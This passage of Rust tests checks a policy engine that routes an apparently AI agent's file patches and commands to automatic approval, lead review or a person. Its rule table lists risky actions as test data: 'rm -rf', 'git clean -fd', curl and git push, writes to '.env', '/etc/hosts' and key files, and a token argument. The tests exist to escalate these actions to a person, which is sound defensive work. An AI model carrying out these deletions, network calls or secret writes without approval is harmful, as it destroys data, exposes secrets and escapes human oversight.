        assert_eq!(
            summary(&without_ruff.unwrap()).0,
            ["python3 -m py_compile {file}".to_owned()]
        );
        let without_node = defaults(&[("package.json", "{}")], &[]).unwrap();
        assert!(without_node.checks.is_empty());
        assert_eq!(summary(&without_node).1, ["npm test".to_owned()]);
    }

    #[test]
    fn an_existing_policy_is_never_overwritten() {
        let root = project(&[("package.json", "{}")]);
        std::fs::create_dir(root.path().join(".voff")).unwrap();
        let mine = "{\"max_patch_lines\": 7}\n";
        std::fs::write(root.path().join(PROJECT_POLICY_PATH), mine).unwrap();
        assert_eq!(write_default_project_policy(root.path()).unwrap(), None);
        assert_eq!(
            std::fs::read_to_string(root.path().join(PROJECT_POLICY_PATH)).unwrap(),
            mine
        );

        let fresh = project(&[("Cargo.toml", "")]);
        let path = write_default_project_policy(fresh.path()).unwrap().unwrap();
        let written = std::fs::read_to_string(&path).unwrap();
        // The user edits the file; a second run keeps the edit.
        let edited = written.replace("400", "50");
        std::fs::write(&path, &edited).unwrap();
        assert_eq!(write_default_project_policy(fresh.path()).unwrap(), None);
        assert_eq!(std::fs::read_to_string(&path).unwrap(), edited);
        assert_eq!(
            ProjectPolicy::load(fresh.path()).unwrap().max_patch_lines,
            50
        );
    }

    #[cfg(unix)]
    #[test]
    fn a_symlinked_policy_location_is_refused() {
        let outside = tempfile::tempdir().unwrap();
        let root = project(&[("Cargo.toml", "")]);
        std::os::unix::fs::symlink(outside.path(), root.path().join(".voff")).unwrap();
        assert!(write_default_project_policy(root.path()).is_err());
        assert!(!outside.path().join("policy.json").exists());

        let target = outside.path().join("target.json");
        let linked = project(&[("Cargo.toml", "")]);
        std::fs::create_dir(linked.path().join(".voff")).unwrap();
        std::os::unix::fs::symlink(&target, linked.path().join(PROJECT_POLICY_PATH)).unwrap();
        assert_eq!(write_default_project_policy(linked.path()).unwrap(), None);
        assert!(!target.exists());
    }

    #[test]
    fn the_model_cannot_read_or_write_the_generated_policy() {
        let root = project(&[("package.json", "{}")]);
        write_default_project_policy(root.path()).unwrap().unwrap();
        let workspace = ScopedWorkspace::new(root.path(), 1 << 20).unwrap();
        assert!(matches!(
            workspace.read_text(Path::new(PROJECT_POLICY_PATH)),
            Err(ToolError::SensitivePath)
        ));
        assert!(matches!(
            workspace.propose_replacement(
                TaskId::new(),
                Path::new(PROJECT_POLICY_PATH),
                "{}".into()
            ),
            Err(ToolError::SensitivePath)
        ));
    }

    fn patch(paths: &[&str], checked: bool) -> ActionFacts {
        ActionFacts {
            action: "file.patch".into(),
            paths: paths.iter().map(PathBuf::from).collect(),
            checked,
            ..ActionFacts::default()
        }
    }

    fn command(argv: &[&str], allow_listed: bool) -> ActionFacts {
        ActionFacts {
            action: "process.test".into(),
            argv: argv.iter().map(|arg| (*arg).to_owned()).collect(),
            allow_listed,
            ..ActionFacts::default()
        }
    }

    fn action(name: &str) -> ActionFacts {
        ActionFacts {
            action: name.into(),
            ..ActionFacts::default()
        }
    }

    /// One row per rule: the facts, the route and the rule that decides.
    /// `questions` sets the escalation of unanswered questions, within
    /// bounds; a policy without it is written and read as before.
    #[test]
    fn question_escalation_is_read_from_the_policy_within_bounds() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join(".voff")).unwrap();
        let write =
            |json: &str| std::fs::write(dir.path().join(PROJECT_POLICY_PATH), json).unwrap();
        write(r#"{"questions":{"timeout_seconds":120,"handoffs":4}}"#);
        assert_eq!(
            ProjectPolicy::load(dir.path()).unwrap().questions,
            Some(QuestionEscalation {
                timeout_seconds: 120,
                handoffs: 4
            })
        );
        write(r#"{"questions":{"handoffs":1}}"#);
        assert_eq!(
            ProjectPolicy::load(dir.path()).unwrap().questions,
            Some(QuestionEscalation {
                timeout_seconds: 600,
                handoffs: 1
            })
        );
        for bad in [
            r#"{"questions":{"timeout_seconds":86401}}"#,
            r#"{"questions":{"handoffs":11}}"#,
            r#"{"questions":{"steps":2}}"#,
        ] {
            write(bad);
            assert!(
                matches!(
                    ProjectPolicy::load(dir.path()),
                    Err(EngineError::InvalidProjectPolicy(_))
                ),
                "{bad}"
            );
        }
        let plain = serde_json::to_string(&ProjectPolicy::default()).unwrap();
        assert!(!plain.contains("questions"), "{plain}");
    }

    #[test]
    fn a_person_only_rule_names_its_category() {
        let deletes = command(&["rm", "-r", "fixtures/old"], false);
        assert_eq!(person_category(&deletes), Some(ActionCategory::Deletion));
        let emptied = ActionFacts {
            empties_file: true,
            ..patch(&["api/value.txt"], true)
        };
        assert_eq!(person_category(&emptied), Some(ActionCategory::Deletion));
        for (facts, category) in [
            (command(&["curl", "x"], false), ActionCategory::Network),
            (
                command(&["cargo", "add", "serde"], true),
                ActionCategory::Dependency,
            ),
            (patch(&[".env"], true), ActionCategory::Secrets),
            (
                patch(&["/etc/hosts"], true),
                ActionCategory::OutsideWorkspace,
            ),
            (action("workspace.deliver"), ActionCategory::Deploy),
            (action("file.erase"), ActionCategory::Irreversible),
            (
                ActionFacts {
                    unreadable: true,
                    ..action("process.test")
                },
                ActionCategory::Irreversible,
            ),
        ] {
            assert_eq!(person_category(&facts), Some(category), "{facts:?}");
        }
        for facts in [
            action("file.read"),
            patch(&["src/lib.rs"], false),
            command(&["cargo", "test"], true),
        ] {
            assert_eq!(person_category(&facts), None, "{facts:?}");
        }
    }

    #[test]
    fn rule_table() {
        let rows: Vec<(ActionFacts, Route, &str)> = vec![
            (
                patch(&["src/app.js"], true),
                Route::Automatic,
                "automatic: owned patch that passed the project's checks",
            ),
            (
                patch(&["src/app.js"], false),
                Route::LeadReview,
                "lead: patch no project check covers",
            ),
            (
                command(&["node", "app.js"], true),
                Route::Automatic,
                "automatic: allow-listed build or test command",
            ),
            (
                command(&["node", "app.js"], false),
                Route::LeadReview,
                "lead: command outside the allow-list",
            ),
            (
                action("task.complete"),
                Route::LeadReview,
                "lead: completion with its full diff and evidence",
            ),
            (
                action("file.read"),
                Route::Automatic,
                "automatic: task start authority",
            ),
            (
                action("task.plan"),
                Route::Automatic,
                "automatic: task start authority",
            ),
            (
                patch(&["../outside.js"], true),
                Route::Person,
                "person: writes outside the workspace",
            ),
            (
                patch(&["/etc/hosts"], true),
                Route::Person,
                "person: writes outside the workspace",
            ),
            (
                patch(&["config/.env.local"], true),
                Route::Person,
                "person: secrets",
            ),
            (
                patch(&["keys/server.pem"], true),
                Route::Person,
                "person: secrets",
            ),
            (
                command(&["node", "app.js", "API_TOKEN=abc"], true),
                Route::Person,
                "person: secrets",
            ),
            (
                patch(&["package.json"], true),
                Route::Person,
                "person: dependency change",
            ),
            (
                patch(&["Cargo.lock"], true),
                Route::Person,
                "person: dependency change",
            ),
            (
                command(&["npm", "install", "left-pad"], true),
                Route::Person,
                "person: dependency change",
            ),
            (
                command(&["cargo", "add", "serde"], true),
                Route::Person,
                "person: dependency change",
            ),
            (
                command(&["curl", "example.com"], true),
                Route::Person,
                "person: network access",
            ),
            (
                command(&["git", "push"], true),
                Route::Person,
                "person: network access",
            ),
            (
                command(&["node", "fetch.js", "https://example.com"], true),
                Route::Person,
                "person: network access",
            ),
            (
                command(&["rm", "-rf", "build"], true),
                Route::Person,
                "person: deletion",
            ),
            (
                command(&["git", "clean", "-fd"], true),
                Route::Person,
                "person: deletion",
            ),
            (
                ActionFacts {
                    empties_file: true,
                    ..patch(&["src/app.js"], true)
                },
                Route::Person,
                "person: deletion",
            ),
            (
                ActionFacts {
                    unreadable: true,
                    ..patch(&["src/app.js"], true)
                },
                Route::Person,
                "person: unreadable action",
            ),
            (
                action("shell.exec"),
                Route::Person,
                "person: unknown action",
            ),
            (
                action("plan.amend"),
                Route::Automatic,
                "automatic: task start authority",
            ),
            (
                ActionFacts {
                    delegated_acceptance: true,
                    ..action("task.complete")
                },
                Route::Automatic,
                "automatic: root acceptance of reviewed delegated work, checked against its criteria and gates",
            ),
            (
                ActionFacts {
                    weakens_gates: true,
                    ..action("plan.amend")
                },
                Route::Person,
                "person: removes or changes a gate check of a started milestone",
            ),
        ];
        for (facts, expected, rule) in rows {
            assert_eq!(route(&facts), (expected, rule), "{facts:?}");
        }
    }

    /// Being checked or allow-listed never lifts a person-only action.
    #[test]
    fn person_rules_come_before_every_automatic_rule() {
        let first_automatic = RULES
            .iter()
            .position(|(_, _, route)| *route != Route::Person)
            .unwrap();
        assert!(
            RULES[first_automatic..]
                .iter()
                .all(|(_, _, route)| *route != Route::Person)
        );
    }

    #[test]
    fn allow_list_matches_exact_argv_or_a_trailing_wildcard() {
        let policy = ProjectPolicy {
            allowed_commands: vec![
                vec!["node".into(), "app.js".into()],
                vec!["cargo".into(), "test".into(), "*".into()],
            ],
            ..ProjectPolicy::default()
        };
        let argv = |words: &[&str]| words.iter().map(|w| (*w).to_owned()).collect::<Vec<_>>();
        assert!(policy.allows_command(&argv(&["node", "app.js"])));
        assert!(!policy.allows_command(&argv(&["node", "app.js", "--inspect"])));
        assert!(!policy.allows_command(&argv(&["node", "other.js"])));
        assert!(policy.allows_command(&argv(&["cargo", "test"])));
        assert!(policy.allows_command(&argv(&["cargo", "test", "-p", "x"])));
        assert!(!policy.allows_command(&argv(&["cargo", "build"])));
    }

    #[test]
    fn changed_lines_counts_both_sides_of_the_changed_middle() {
        assert_eq!(changed_lines("a\nb\nc\n", "a\nb\nc\n"), 0);
        assert_eq!(changed_lines("a\nb\nc\n", "a\nx\nc\n"), 2);
        assert_eq!(changed_lines("", "a\nb\n"), 2);
        assert_eq!(changed_lines("a\nb\n", "a\nb\nc\nd\n"), 2);
    }

    #[test]
    fn a_missing_policy_is_the_default_and_a_malformed_one_is_an_error() {
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(
            ProjectPolicy::load(dir.path()).unwrap(),
            ProjectPolicy::default()
        );
        std::fs::create_dir_all(dir.path().join(".voff")).unwrap();
        std::fs::write(dir.path().join(PROJECT_POLICY_PATH), "{\"unknown\": 1}").unwrap();
        assert!(matches!(
            ProjectPolicy::load(dir.path()),
            Err(EngineError::InvalidProjectPolicy(_))
        ));
        std::fs::write(
            dir.path().join(PROJECT_POLICY_PATH),
            r#"{"checks":[{"extensions":["js"],"program":"sh","args":["-c","true"]}]}"#,
        )
        .unwrap();
        assert!(
            matches!(ProjectPolicy::load(dir.path()), Err(EngineError::InvalidProjectPolicy(message)) if message.contains("sh")),
            "a shell is never a project check"
        );
    }
}
